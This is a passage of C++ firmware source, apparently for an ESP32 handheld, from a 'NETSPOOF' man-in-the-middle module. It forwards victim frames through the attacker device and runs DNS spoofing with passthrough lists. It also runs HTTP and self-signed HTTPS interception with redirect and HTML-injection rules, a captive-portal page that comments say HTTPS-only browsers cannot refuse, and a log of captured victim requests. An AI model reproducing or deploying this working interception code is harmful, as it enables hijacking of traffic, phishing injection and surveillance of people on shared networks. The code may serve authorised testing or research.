    for (int i = 0; i < s_passCount; i++) {
        if (s_passHosts[i] == h) return;
    }
    if (s_passCount < NETSPOOF_DNS_PASS_MAX) s_passHosts[s_passCount++] = h;
    else s_passHosts[NETSPOOF_DNS_PASS_MAX - 1] = h; // newest wins
}

void netspoof_dns_clear_passthrough() { s_passCount = 0; }

 // -- transparent forwarding API -------------------------------------------

bool netspoof_forward_start(String &err) {
    if (!WiFi.isConnected()) {
        err = "forwarding needs the station link";
        return false;
    }
    IPAddress gw;
    uint8_t mac[6];
    if (!netspoof_gateway_info(gw, mac)) {
        err = "gateway unknown (ARP table empty)";
        return false;
    }
    // `netspoof_gateway_info()` falls back to the AP's BSSID, which is its
    // Wi-Fi address - not the router's LAN MAC. Forwarding a victim frame there
    // never reaches the gateway, so force a real ARP resolution first and treat
    // a failure as "no forwarding" (the payload then falls back to its page).
    uint8_t resolved[6];
    if (netspoof_resolve_mac(gw, resolved, 1500)) {
        memcpy(mac, resolved, 6);
    } else {
        err = "gateway MAC unresolved (no ARP answer)";
        return false;
    }
    memcpy(s_gwMac, mac, 6);
    s_gwMacOk = true;
    esp_wifi_get_mac(WIFI_IF_STA, s_myMac);
    _fwdPeersClear();
    s_forwardActive = true;
    Serial.printf("[NETSPOOF] forwarding ON via %s\n", _macStr(s_gwMac).c_str());
    return true;
}

void netspoof_forward_stop() {
    if (!s_forwardActive) return;
    s_forwardActive = false;
    s_gwMacOk = false;
    _fwdPeersClear();
    Serial.printf(
        "[NETSPOOF] forwarding OFF (%lu frames, %lu bytes, %lu failed)\n", (unsigned long)s_fwdFrames,
        (unsigned long)s_fwdBytes, (unsigned long)s_fwdDropped
    );
}

bool netspoof_forward_active() { return s_forwardActive; }
uint32_t netspoof_forward_frames() { return s_fwdFrames; }
uint32_t netspoof_forward_dropped() { return s_fwdDropped; }

bool netspoof_http_add_redirect(const String &pattern, const String &url, bool wildcard, String &err) {
    bool ok = _httpAddRule(s_redirRules, s_redirCount, pattern, url, wildcard, err);
    // The host the redirect points at has to keep resolving for real, or the
    // client is sent back to this board (which cannot fetch it) and loops.
    if (ok) netspoof_dns_add_passthrough(_urlHost(url));
    return ok;
}

bool netspoof_http_add_injection(const String &pattern, const String &html, bool wildcard, String &err) {
    return _httpAddRule(s_injectRules, s_injectCount, pattern, html, wildcard, err);
}

/// Arm the page that answers the OS captive-portal probe.
///
/// This is the modern-client route: every current phone decides "is this network
/// captive?" with one plaintext request and then opens the answer in its own
/// sign-in sheet. That sheet is not the browser the user launched, so an
/// HTTPS-only browser (DuckDuckGo, an iPhone with a locked-down Safari) cannot
/// refuse it and no certificate is involved.
void netspoof_http_set_portal_page(const String &html) {
    _ensure_mutex();
    _lock();
    s_portalPage = html;
    _unlock();
}

String netspoof_http_portal_page() {
    _ensure_mutex();
    _lock();
    String copy = s_portalPage;
    _unlock();
    return copy;
}

void netspoof_http_clear_rules() {
    _ensure_mutex();
    _lock();
    s_redirCount = 0;
    s_injectCount = 0;
    s_portalPage = "";
    _unlock();
}

void netspoof_http_clear_injections() {
    _ensure_mutex();
    _lock();
    s_injectCount = 0;
    _unlock();
}

void netspoof_http_clear_redirects() {
    _ensure_mutex();
    _lock();
    s_redirCount = 0;
    _unlock();
}

int netspoof_http_redirect_count() {
    _lock();
    int n = s_redirCount;
    _unlock();
    return n;
}

int netspoof_http_inject_count() {
    _lock();
    int n = s_injectCount;
    _unlock();
    return n;
}

const NetSpoofRule *netspoof_http_redirect_rule(int idx) {
    if (idx < 0 || idx >= s_redirCount) return NULL;
    return &s_redirRules[idx];
}

const NetSpoofRule *netspoof_http_inject_rule(int idx) {
    if (idx < 0 || idx >= s_injectCount) return NULL;
    return &s_injectRules[idx];
}

bool netspoof_http_start(String &err) {
    if (!netspoof_wifi_ready(err)) return false;
    _svcStart();
    _hookInstall();
    s_httpActive = true;

    // The plaintext interceptor works on its own; the HTTPS endpoint is what
    // makes the same rules apply to https:// too. A TLS start failure (usually
    // RAM) must not take the plaintext path down with it.
    String httpsErr;
    if (!netspoof_https_start(httpsErr)) {
        Serial.printf("[NETSPOOF] https unavailable: %s\n", httpsErr.c_str());
    }

    // No rules is allowed: the interceptor then only records what it sees.
    err = "";
    return true;
}

bool netspoof_http_stop(String &err) {
    (void)err;
    String httpsErr;
    netspoof_https_stop(httpsErr);
    s_httpActive = false;
    if (!s_dnsActive) _hookUninstall();
    _svcStopIfIdle();
    return true;
}

// ===========================================================================
// 8b. HTTPS endpoint (self-signed TLS, same rules as HTTP)
// ===========================================================================

uint16_t netspoof_https_port() { return NETSPOOF_HTTPS_PORT; }

/// HTTP method name for a httpd request (HTTP_ANY handlers see every method).
static const char *_httpsMethodName(int method) {
    switch (method) {
        case HTTP_GET: return "GET";
        case HTTP_POST: return "POST";
        case HTTP_PUT: return "PUT";
        case HTTP_DELETE: return "DELETE";
        case HTTP_HEAD: return "HEAD";
        case HTTP_OPTIONS: return "OPTIONS";
        case HTTP_PATCH: return "PATCH";
        case HTTP_TRACE: return "TRACE";
        case HTTP_CONNECT: return "CONNECT";
        default: return "HTTP";
    }
}

/**
 * @brief Record one HTTPS request, including the peer address.
 *
 * httpd does not expose the peer address on the request object, so it is read
 * from the accepted socket and mapped back to a MAC through the ARP table (the
 * MAC is cosmetic; the IP is the useful part).
 */
static void _httpsPushCapture(
    httpd_req_t *req, const char *method, const String &host, const String &path, uint8_t action
) {
    uint32_t ipWire = 0;
    char macStr[18] = "00:00:00:00:00:00";
    int fd = httpd_req_to_sockfd(req);
    if (fd >= 0) {
        struct sockaddr_in sa;
        socklen_t sl = sizeof(sa);
        memset(&sa, 0, sizeof(sa));
        if (getpeername(fd, (struct sockaddr *)&sa, &sl) == 0 && sa.sin_family == AF_INET) {
            ipWire = sa.sin_addr.s_addr;
            IPAddress peer(ipWire);
            uint8_t mac[6];
            if (_arpTableLookup(peer, mac) && !_isZeroMac(mac)) {
                String m = _macStr(mac);
                strncpy(macStr, m.c_str(), sizeof(macStr) - 1);
            }
        }
    }
    String reqLine = String(method) + " " + path + " HTTP/1.1";
    _capturePushEx(
        NETSPOOF_CAPTURE_HTTPS, ipWire, macStr, method, host.c_str(), path.c_str(), reqLine.c_str(), action
    );
}

/**
 * @brief Send one injection rule's page without a large internal allocation.
 *
 * A page was copied into an Arduino String and handed to httpd in one piece. On
 * this board a malloc below 32 KB comes from internal DRAM, so every 4 KB fetch
 * created and destroyed a 4 KB internal block: the total free figure barely
 * moved, but the largest free block collapsed (measured 7.4 KB -> 2.2 KB over
 * four fetches) and the endpoint refused the next handshake. The page now goes
 * out in 512-byte pieces straight from a PSRAM copy, so the internal heap never
 * sees an allocation proportional to the body.
 */
static bool _httpsSendBody(httpd_req_t *req, int ruleIndex) {
    char *body = nullptr;
    size_t len = 0;
    _ensure_mutex();
    _lock();
    if (ruleIndex >= 0 && ruleIndex < s_injectCount) {
        len = s_injectRules[ruleIndex].value.length();
        if (len) {
            body = (char *)heap_caps_malloc(len, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
            if (body == nullptr) body = (char *)malloc(len);
            if (body) memcpy(body, s_injectRules[ruleIndex].value.c_str(), len);
        }
    }
    _unlock();

    if (body == nullptr || len == 0) {
        if (body) heap_caps_free(body);
        return httpd_resp_send(req, NULL, 0) == ESP_OK;
    }

    const size_t kChunk = 512;
    esp_err_t e = ESP_OK;
    for (size_t off = 0; off < len && e == ESP_OK; off += kChunk) {
        size_t n = (len - off) < kChunk ? (len - off) : kChunk;
        e = httpd_resp_send_chunk(req, body + off, n);
    }
    if (e == ESP_OK) e = httpd_resp_send_chunk(req, NULL, 0);
    heap_caps_free(body);
    return e == ESP_OK;
}

/**
 * @brief Catch-all handler for the HTTPS endpoint.
 *
 * Applies the same redirect/injection rules as the plaintext interceptor, so a
 * `redirect * http://...` payload now covers an https:// request as well. The
 * TLS layer has already presented the self-signed certificate by the time this
 * runs; the client has either accepted the warning or does not validate.
 */
static esp_err_t _httpsHandler(httpd_req_t *req) {
    if (!s_httpsActive) {
        httpd_resp_set_status(req, "503 Service Unavailable");
        httpd_resp_send(req, "not running", 11);
        return ESP_OK;
    }

    String host;
    char hostBuf[64];
    if (httpd_req_get_hdr_value_str(req, "Host", hostBuf, sizeof(hostBuf)) == ESP_OK) {
        host = hostBuf;
        host.trim();
    }
    host.toLowerCase();

    String path = req->uri[0] ? req->uri : "/";
    if (path.length() > 95) path = path.substring(0, 95); // capture field width
    const char *method = _httpsMethodName(req->method);
    String url = "https://" + host + path;

    NetSpoofWebDecision d;
    _webDecide(host, url, d, false);

    s_httpsRequests++;
    if (d.redirect < 0 && d.inject < 0) {
        _httpsPushCapture(req, method, host, path, 0);
        httpd_resp_set_status(req, "404 Not Found");
        httpd_resp_set_type(req, "text/plain; charset=utf-8");
        httpd_resp_send(req, "no rule", 7);
        return ESP_OK;
    }

    if (d.redirect >= 0) {
        _httpsPushCapture(req, method, host, path, 1);
        httpd_resp_set_status(req, "302 Found");
        httpd_resp_set_hdr(req, "Location", d.location.c_str());
        httpd_resp_set_hdr(req, "Cache-Control", "no-store");
        httpd_resp_set_hdr(req, "Connection", "close");
        httpd_resp_send(req, NULL, 0);
        s_httpsRedirected++;
    } else {
        _httpsPushCapture(req, method, host, path, 2);
        httpd_resp_set_status(req, "200 OK");
        httpd_resp_set_type(req, "text/html; charset=utf-8");
        httpd_resp_set_hdr(req, "Cache-Control", "no-store");
        httpd_resp_set_hdr(req, "Connection", "close");
        _httpsSendBody(req, d.inject);
        s_httpsInjected++;
    }
    return ESP_OK;
}

bool netspoof_https_start(String &err) {
    if (s_httpsActive) return true;
    if (!netspoof_wifi_ready(err)) return false;

    // The TLS record buffers must come from PSRAM here; see the allocator note
    // above. Set before httpd_ssl_start() parses the certificate and creates
    // the first SSL context.
    _ensureMbedtlsPsram();
    _ensure_mutex();

    httpd_ssl_config_t cfg = HTTPD_SSL_CONFIG_DEFAULT();
    cfg.servercert = (const uint8_t *)NETSPOOF_HTTPS_CERT;
    cfg.servercert_len = sizeof(NETSPOOF_HTTPS_CERT);
    cfg.prvtkey_pem = (const uint8_t *)NETSPOOF_HTTPS_KEY;
    cfg.prvtkey_len = sizeof(NETSPOOF_HTTPS_KEY);
    cfg.port_secure = NETSPOOF_HTTPS_PORT;
    cfg.transport_mode = HTTPD_SSL_TRANSPORT_SECURE;
    cfg.tls_handshake_timeout_ms = 8000;

    // One TLS socket at a time. A second slot was tried and measured: internal
    // free fell to 12,316 B (largest 4,084) with the second slot reserved and
    // every handshake then died with `unexpected eof` - the session structures
    // the pool reserves are internal, so the second slot starved the handshake
    // it was meant to help. Back to one, with lru_purge evicting a stuck
    // handshake instead of exhausting the pool. What made repeated sessions
    // expensive was the body copy, not the pool width; see _httpsSendBody().
    cfg.httpd.max_open_sockets = 1;
    // Measured on the T-Embed (row 309): with the station up and the interceptor
    // armed the internal pool sits at ~23.7 KB free with a 13.3 KB largest block,
    // so a 12,288 B task stack (plus its TCB) is refused with ESP_ERR_HTTPD_TASK
    // and no HTTPS responder ever exists - which is what Chrome rendered as "This
    // site doesn't support a secure connection". 8 KB still leaves room for the
    // mbedtls handshake (the framework default for the TLS server is 10,240) and
    // fits the largest contiguous block.
    cfg.httpd.stack_size = 8192;
    // ...and the stack itself has to live in PSRAM.  With an internal stack the
    // endpoint kept ~6.1 KB internal free (largest 2.8 KB), which is why
    // `httpd_accept_conn: session creation failed` closed every TLS connection
    // before the handshake: 12.6 KB of the small internal pool went to this task
    // alone.  The board has 8 MB of PSRAM and CONFIG_FREERTOS_TASK_CREATE_ALLOW_EXT_MEM,
    // so the TLS task is the right thing to move out of it.
    cfg.httpd.task_caps = (MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
    cfg.httpd.core_id = tskNO_AFFINITY;
    cfg.httpd.lru_purge_enable = true;
    cfg.httpd.recv_wait_timeout = 5;
    cfg.httpd.send_wait_timeout = 5;
    cfg.httpd.uri_match_fn = httpd_uri_match_wildcard;

    esp_err_t e = httpd_ssl_start(&s_httpsServer, &cfg);
    if (e != ESP_OK) {
        s_httpsServer = NULL;
        err = String("https server start failed: ") + esp_err_to_name(e);
        return false;
    }

    httpd_uri_t uri = {};
    uri.uri = "/*";
    uri.method = (httpd_method_t)HTTP_ANY;
    uri.handler = _httpsHandler;
    uri.user_ctx = NULL;
    e = httpd_register_uri_handler(s_httpsServer, &uri);
    if (e != ESP_OK) {
        httpd_ssl_stop(s_httpsServer);
        s_httpsServer = NULL;
        err = String("https handler registration failed: ") + esp_err_to_name(e);
        return false;
    }

    // A client that rejects the self-signed certificate aborts the handshake and
    // retries, and esp_https_server logs every failed session at ERROR. That is
    // expected here (the certificate is self-signed by design) and a busy client
    // can emit dozens of those lines a second, flooding the console and the USB
    // debug channel for the whole run. Mute that one tag while the endpoint is
    // up; netspoof_https_stop() restores the default.
    esp_log_level_set("esp_https_server", ESP_LOG_NONE);

    s_httpsActive = true;
    // The victim must be able to reach this endpoint, so the DNS responder has
    // to run even when the payload has no `dns` line. If it was already up,
    // leave ownership alone and the user's rules survive HTTPS stopping.
    _svcStart();
    _hookInstall();
    if (!s_dnsActive) {
        s_dnsActive = true;
        s_httpsOwnsDns = true;
    }
    Serial.printf(
        "[NETSPOOF] https endpoint on :%d (self-signed; clients must accept the warning)\n",
        NETSPOOF_HTTPS_PORT
    );
    err = "";
    return true;
}

bool netspoof_https_stop(String &err) {
    (void)err;
    if (s_httpsServer) {
        httpd_ssl_stop(s_httpsServer);
        s_httpsServer = NULL;
        esp_log_level_set("esp_https_server", ESP_LOG_ERROR);
    }
    bool was = s_httpsActive;
    s_httpsActive = false;
    if (s_httpsOwnsDns) {
        s_httpsOwnsDns = false;
        if (!s_httpActive) s_dnsActive = false;
    }
    if (!s_httpActive && !s_dnsActive) _hookUninstall();
    _svcStopIfIdle();
    if (was) Serial.println("[NETSPOOF] https endpoint stopped");
    return true;
}

bool netspoof_https_active() { return s_httpsActive; }
uint32_t netspoof_https_requests() { return s_httpsRequests; }
uint32_t netspoof_https_redirected() { return s_httpsRedirected; }
uint32_t netspoof_https_injected() { return s_httpsInjected; }

// ===========================================================================
// 9. Captures
// ===========================================================================

int netspoof_capture_count() { return s_captureCount; }

uint32_t netspoof_capture_total() { return s_captureTotal; }

const char *netspoof_capture_kind_name(uint8_t kind) {
    switch (kind) {
        case NETSPOOF_CAPTURE_DNS: return "dns";
        case NETSPOOF_CAPTURE_HTTPS: return "https";
        default: return "http";
    }
}

const NetSpoofCapture *netspoof_capture(int idx) {
    NetSpoofCapture *ring = s_captures();
    if (idx < 0 || idx >= s_captureCount || ring == nullptr) return NULL;
    return &ring[idx];
}

void netspoof_capture_clear() { s_captureCount = 0; }

// ===========================================================================
// 10. Lifecycle
// ===========================================================================

void netspoof_cleanup() {
    String httpsErr;
    netspoof_forward_stop();
    netspoof_dns_clear_passthrough();
    netspoof_https_stop(httpsErr);
    s_dnsActive = false;
    s_httpActive = false;
    _hookUninstall();
 // tunable `mitm.arp_restore_on_stop` (default 1 = the old behaviour).
    // Off is a deliberate debugging choice that leaves the victims' ARP caches
    // pointed at us after the run - never the default, because it strands hosts.
    if (tuneGetByName("mitm.arp_restore_on_stop", nullptr)) netspoof_arp_restore_all();
    s_svcRun = false;
    // Let the service task notice and exit on its own; it owns its own handle.
    for (int i = 0; i < 20 && s_svcTask; i++) vTaskDelay(pdMS_TO_TICKS(10));
    s_captureCount = 0;
    s_targetCount = 0;
}

#endif // !LITE_VERSION
